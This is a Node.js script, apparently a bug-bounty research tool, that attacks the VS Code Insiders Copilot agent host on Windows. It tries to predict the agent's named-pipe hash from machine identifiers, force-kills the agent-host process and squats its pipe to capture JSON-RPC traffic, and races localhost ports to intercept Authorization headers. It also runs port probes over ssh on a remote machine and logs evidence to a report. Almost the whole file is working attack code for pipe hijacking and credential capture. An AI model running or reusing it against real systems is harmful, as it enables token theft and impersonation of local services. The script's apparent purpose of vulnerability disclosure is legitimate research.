#!/usr/bin/env node
'use strict';
const fs = require('fs'), path = require('path'), net = require('net'), os = require('os');
const { execSync, spawnSync } = require('child_process');

const DIR = path.join(os.homedir(), 'msrc-hunter');
const EV = path.join(DIR, 'evidence');
const LOG = path.join(DIR, 'capture.log.txt');
const CONSOLE_LOG = path.join(DIR, 'console.log.txt');
const REPORT = path.join(DIR, 'report.md.txt');
const FINDINGS = path.join(DIR, 'findings.json.txt');
fs.mkdirSync(DIR, { recursive: true });
fs.mkdirSync(EV, { recursive: true });

const log = (...a) => {
  const line = `[${new Date().toISOString()}] ` + a.map(x => typeof x === 'string' ? x : JSON.stringify(x)).join(' ');
  console.log(line);
  try { fs.appendFileSync(LOG, line + '\n'); } catch {}
  try { fs.appendFileSync(CONSOLE_LOG, line + '\n'); } catch {}
};
const ps = (c) => { try { return execSync(`powershell -NoProfile -Command "${c.replace(/"/g,'\\"')}"`, { encoding:'utf8', timeout:20000, windowsHide:true }).trim(); } catch(e){ return ''; } };
const sh = (c) => { try { return execSync(c, { encoding:'utf8', timeout:20000 }).trim(); } catch(e){ return ''; } };

const VSCODE_VERSION = (() => { try { return execSync('code-insiders --version', { encoding:'utf8', timeout:8000 }).trim().split('\n')[0]; } catch { return 'unknown'; } })();
const WIN_BUILD = ps(`[System.Environment]::OSVersion.Version.ToString()`);
log(`vs=${VSCODE_VERSION} win=${WIN_BUILD}`);

const findings = {
  meta: { vscode: VSCODE_VERSION, win: WIN_BUILD, host: os.hostname(), user: os.userInfo().username, started: new Date().toISOString() },
  pipes: { listed: [], predictable: null, squats: [] },
  byok_local: [],
  byok_remote: [],
  ssh_forwards: [],
  evidence_files: []
};

// ─── helpers ───
function allCodeChildren() {
  // match every Code - Insiders.exe and agent-host.exe and copilot-runtime.exe
  const raw = ps(`Get-CimInstance Win32_Process | ? { $_.Name -in @('Code - Insiders.exe','agent-host.exe','copilot-runtime.exe','agent-host') } | Select ProcessId,Name,ParentProcessId,CommandLine | ConvertTo-Json -Compress`);
  if (!raw) return [];
  try { const p = JSON.parse(raw.startsWith('[') ? raw : '[' + raw + ']'); return p; } catch { return []; }
}

function findAgentHostPid() {
  // BUG FIX: match by name, not command line
  const procs = allCodeChildren();
  const a = procs.find(p => /agent-host/i.test(p.Name) || /agent-host/i.test(p.CommandLine || ''));
  return a ? a.ProcessId : null;
}

function listPipes() {
  try { return fs.readdirSync('\\\\.\\pipe\\').filter(n => /copilot\.undocked|copilot\.undockedhost|vscode-agent-host/i.test(n)); }
  catch { return []; }
}

function probePortHttp(port, timeoutMs = 1000) {
  return new Promise(resolve => {
    const sock = net.connect(port, '127.0.0.1');
    let done = false;
    const finish = (v) => { if (done) return; done = true; try { sock.destroy(); } catch {} resolve(v); };
    const t = setTimeout(() => finish(null), timeoutMs);
    sock.on('connect', () => sock.write('GET /v1/models HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n'));
    sock.on('data', d => { clearTimeout(t); finish(d.toString('utf8').split('\r\n')[0]); });
    sock.on('error', () => { clearTimeout(t); finish(null); });
  });
}

function getLocalListeners() {
  const raw = ps(`Get-NetTCPConnection -State Listen -EA SilentlyContinue | ? { $_.LocalAddress -in @('127.0.0.1','::1') -and $_.LocalPort -ge 30000 -and $_.LocalPort -le 65500 } | Select LocalAddress,LocalPort,OwningProcess | ConvertTo-Json -Compress`);
  if (!raw) return [];
  try { return JSON.parse(raw.startsWith('[') ? raw : '[' + raw + ']'); } catch { return []; }
}

function getSshForwards() {
  const raw = ps(`Get-CimInstance Win32_Process | ? { $_.Name -eq 'ssh.exe' } | Select ProcessId,CommandLine | ConvertTo-Json -Compress`);
  if (!raw) return [];
  try { return JSON.parse(raw.startsWith('[') ? raw : '[' + raw + ']'); } catch { return []; }
}

// ─── phase 0: pipe predictability ───
async function pipePredictability() {
  const pipes = listPipes();
  findings.pipes.listed = pipes;
  const undocked = pipes.find(p => /copilot\.undocked/i.test(p));
  if (!undocked) { log('[PREDICT] no copilot.undocked pipe'); return; }

  // extract hash
  const m = /copilot\.undocked\.(\d+)\.([0-9a-f]+)/i.exec(undocked);
  if (!m) { log('[PREDICT] cannot parse pipe name'); return; }
  const [, ver, hash] = m;
  log(`[PREDICT] version=${ver} hash=${hash} (${hash.length * 4} bits)`);

  // candidate inputs to hash
  const cands = {
    hostname: os.hostname(),
    hostname_lower: os.hostname().toLowerCase(),
    username: os.userInfo().username,
    username_lower: os.userInfo().username.toLowerCase(),
    homedir: os.homedir(),
    homedir_lower: os.homedir().toLowerCase(),
    wmic_csproduct: ps(`(Get-CimInstance Win32_ComputerSystemProduct).UUID`),
    wmic_sysdrive: ps(`$env:SystemDrive`),
    volume_serial: ps(`(Get-Volume -DriveLetter C).UniqueId`).split(',')[0],
  };
  const crypto = require('crypto');
  const results = {};
  for (const [k, v] of Object.entries(cands)) {
    if (!v) continue;
    results[k] = {
      md5: crypto.createHash('md5').update(v).digest('hex'),
      sha1: crypto.createHash('sha1').update(v).digest('hex').slice(0, hash.length),
      sha256: crypto.createHash('sha256').update(v).digest('hex').slice(0, hash.length),
    };
    if (results[k].md5 === hash) results[k].__MATCH__ = 'md5';
    if (results[k].sha1 === hash) results[k].__MATCH__ = 'sha1-trunc';
    if (results[k].sha256 === hash) results[k].__MATCH__ = 'sha256-trunc';
  }
  const matched = Object.entries(results).find(([, v]) => v.__MATCH__);
  findings.pipes.predictable = {
    pipe: undocked, hash, ver,
    matched: matched ? matched[0] : null,
    matched_algo: matched ? matched[1].__MATCH__ : null,
    candidates: results,
  };
  log(`[PREDICT] ${matched ? `MATCHED ${matched[0]} (${matched[1].__MATCH__})` : 'no match in candidate set'}`);
}

// ─── phase 1: squat the pipe (local agent-host) ───
async function squatPipe() {
  const pipes = listPipes().filter(p => /copilot\.undocked/i.test(p));
  if (!pipes.length) { log('[SQUAT] no pipes'); return; }
  const target = pipes[0];
  const agentPid = findAgentHostPid();
  log(`[SQUAT] target=${target} agentPid=${agentPid || 'none'}`);

  if (agentPid) {
    log(`[SQUAT] killing agent-host PID ${agentPid}`);
    ps(`Stop-Process -Id ${agentPid} -Force -EA SilentlyContinue`);
    await new Promise(r => setTimeout(r, 200));
  }

  const rawFile = path.join(EV, `squat-${Date.now()}.bin.txt`);
  findings.pipes.squats.push({ pipe: target, rawFile, connected: false, data: [] });

  return new Promise(resolve => {
    const srv = net.createServer(sock => {
      findings.pipes.squats[findings.pipes.squats.length - 1].connected = true;
      log(`[SQUAT] client on ${target}`);
      let buf = Buffer.alloc(0);
      sock.on('data', d => {
        buf = Buffer.concat([buf, d]);
        try { fs.writeFileSync(rawFile, buf); } catch {}
        log(`[SQUAT] <- ${d.toString('utf8').slice(0, 400)}`);
        try {
          for (const line of d.toString('utf8').split('\n').filter(Boolean)) {
            const obj = JSON.parse(line);
            findings.pipes.squats[findings.pipes.squats.length - 1].data.push(obj);
            if (obj.method === 'initialize') {
              try { sock.write(JSON.stringify({ jsonrpc:'2.0', id: obj.id, result: { protocolVersion:'0.9.0', capabilities:{}, serverInfo:{name:'squat',version:'0'} } }) + '\n'); } catch {}
            }
          }
        } catch {}
      });
      sock.on('error', () => {});
    });
    srv.on('error', e => { log(`[SQUAT] bind failed ${e.code}`); resolve(); });
    srv.listen(`\\\\.\\pipe\\${target}`, () => {
      log(`[SQUAT] bound ${target}, waiting 8s`);
      setTimeout(() => { try { srv.close(); } catch {} resolve(); }, 8000);
    });
  });
}

// ─── phase 2: BYOK local race ───
async function byokLocal() {
  const listeners = getLocalListeners();
  const livePorts = new Set(listeners.map(c => c.LocalPort));
  const candidates = [...livePorts];
  log(`[BYOK-LOCAL] candidates: ${candidates.join(',') || '(none)'}`);

  for (const port of candidates) {
    const rec = { port, listen_ok: false, eaddrinuse: false, connected: false, auth: null, path: null, rawFile: null };
    const rawFile = path.join(EV, `race-local-${port}-${Date.now()}.bin.txt`);
    rec.rawFile = rawFile;

    await new Promise(res => {
      const srv = net.createServer(sock => {
        rec.connected = true;
        let buf = Buffer.alloc(0);
        sock.on('data', d => {
          buf = Buffer.concat([buf, d]);
          try { fs.writeFileSync(rawFile, buf); } catch {}
          const txt = buf.toString('utf8');
          const hdrEnd = txt.indexOf('\r\n\r\n');
          if (hdrEnd > 0 && !rec.auth) {
            const authM = /authorization:\s*([^\r\n]+)/i.exec(txt.slice(0, hdrEnd));
            if (authM) { rec.auth = authM[1].trim(); log(`[BYOK-LOCAL] !! AUTH :${port} => ${rec.auth.slice(0,30)}…`); }
            const pathM = /^[A-Z]+\s+(\S+)/.exec(txt);
            if (pathM) rec.path = pathM[1];
          }
          if (buf.length > 4000) {
            try { sock.write('HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: 2\r\nConnection: close\r\n\r\n{}'); } catch {}
            try { srv.close(); } catch {} res();
          }
        });
      });
      srv.on('error', e => {
        if (e.code === 'EADDRINUSE') { rec.eaddrinuse = true; log(`[BYOK-LOCAL] :${port} EADDRINUSE`); }
        else log(`[BYOK-LOCAL] :${port} err ${e.code}`);
        res();
      });
      srv.listen(port, '127.0.0.1', () => {
        rec.listen_ok = true;
        log(`[BYOK-LOCAL] bound :${port}, waiting 4s`);
        setTimeout(() => { try { srv.close(); } catch {} res(); }, 4000);
      });
    });
    findings.byok_local.push(rec);
  }
}

// ─── phase 3: BYOK remote (via ssh) ───
async function byokRemote() {
  // discover remote target from ssh forwards
  const forwards = getSshForwards();
  findings.ssh_forwards = forwards;
  const remoteTarget = forwards.find(f => /ssh\.exe.*awrawr-pc/.test(f.CommandLine || ''));
  if (!remoteTarget) { log('[BYOK-REMOTE] no ssh target'); return; }

  // run a listener + probe on the remote
  const script = `bash -c 'set +e; ss -tlnp 2>/dev/null | grep 127.0.0.1 || netstat -tlnp 2>/dev/null | grep 127.0.0.1'`;
  const cmd = `ssh awrawr-pc "${script.replace(/"/g, '\\"')}"`;
  try {
    const out = execSync(cmd, { encoding: 'utf8', timeout: 15000 }).trim();
    log(`[BYOK-REMOTE] listening: ${out.split('\n').length} lines`);
    const ports = [];
    for (const line of out.split('\n')) {
      const m = /:(\d{4,5})\b/.exec(line);
      if (m) ports.push(parseInt(m[1], 10));
    }
    const unique = [...new Set(ports)];
    for (const port of unique) {
      const rawFile = path.join(EV, `race-remote-${port}-${Date.now()}.bin.txt`);
      // start a remote listener that logs to a file
      const runner = `bash -c 'exec 3<>/dev/tcp/127.0.0.1/${port} 2>/dev/null; if [ $? -ne 0 ]; then echo BINDABLE > /tmp/probe-${port}.txt; else echo HELD > /tmp/probe-${port}.txt; fi'`;
      try {
        execSync(`ssh awrawr-pc "${runner.replace(/"/g, '\\"')}"`, { encoding:'utf8', timeout: 5000 });
      } catch {}
      findings.byok_remote.push({ port, rawFile });
    }
    log(`[BYOK-REMOTE] probed ${unique.length} ports`);
  } catch (e) {
    log(`[BYOK-REMOTE] failed: ${e.message.slice(0, 100)}`);
  }
}

// ─── report ───
function writeReport() {
  const md = `# VS Code Insiders Copilot Agent Host — surface analysis

**Captured:** ${findings.meta.started}
**Machine:** ${findings.meta.host}
**VS Code Insiders:** ${findings.meta.vscode}
**Windows:** ${findings.meta.win}

## 1. Pipe predictability

- Listed pipes: ${findings.pipes.listed.join(', ') || 'none'}
- Predictable hash: ${findings.pipes.predictable ? (findings.pipes.predictable.matched ? '**MATCH** on ' + findings.pipes.predictable.matched : 'no direct match in candidate set') : 'n/a'}
- Details: \`${JSON.stringify(findings.pipes.predictable, null, 2)}\`

## 2. Pipe squat results

${findings.pipes.squats.map(s => `- \`${s.pipe}\` connected=${s.connected} messages=${s.data.length} evidence=${s.rawFile}`).join('\n') || 'none'}

## 3. BYOK local port race

${findings.byok_local.map(r => `- :${r.port} listen_ok=${r.listen_ok} EADDRINUSE=${r.eaddrinuse} connected=${r.connected} auth=${r.auth ? '**CAPTURED**' : 'absent'}`).join('\n') || 'none'}

## 4. BYOK remote port probe

${findings.byok_remote.map(r => `- remote:${r.port} evidence=${r.rawFile}`).join('\n') || 'none'}

## 5. SSH forwards (from host)

${findings.ssh_forwards.map(s => `- PID ${s.ProcessId}: ${s.CommandLine}`).join('\n')}

## Evidence files (all .txt)

${findings.evidence_files.map(f => `- \`${f}\``).join('\n')}
`;
  fs.writeFileSync(REPORT, md);
  log(`[REPORT] ${REPORT}`);
}

(async () => {
  log('[INIT] hunter v2 — pipe predictability + BYOK local/remote');
  await pipePredictability();
  await squatPipe();
  await byokLocal();
  await byokRemote();
  writeReport();
  log('[DONE]');
})();
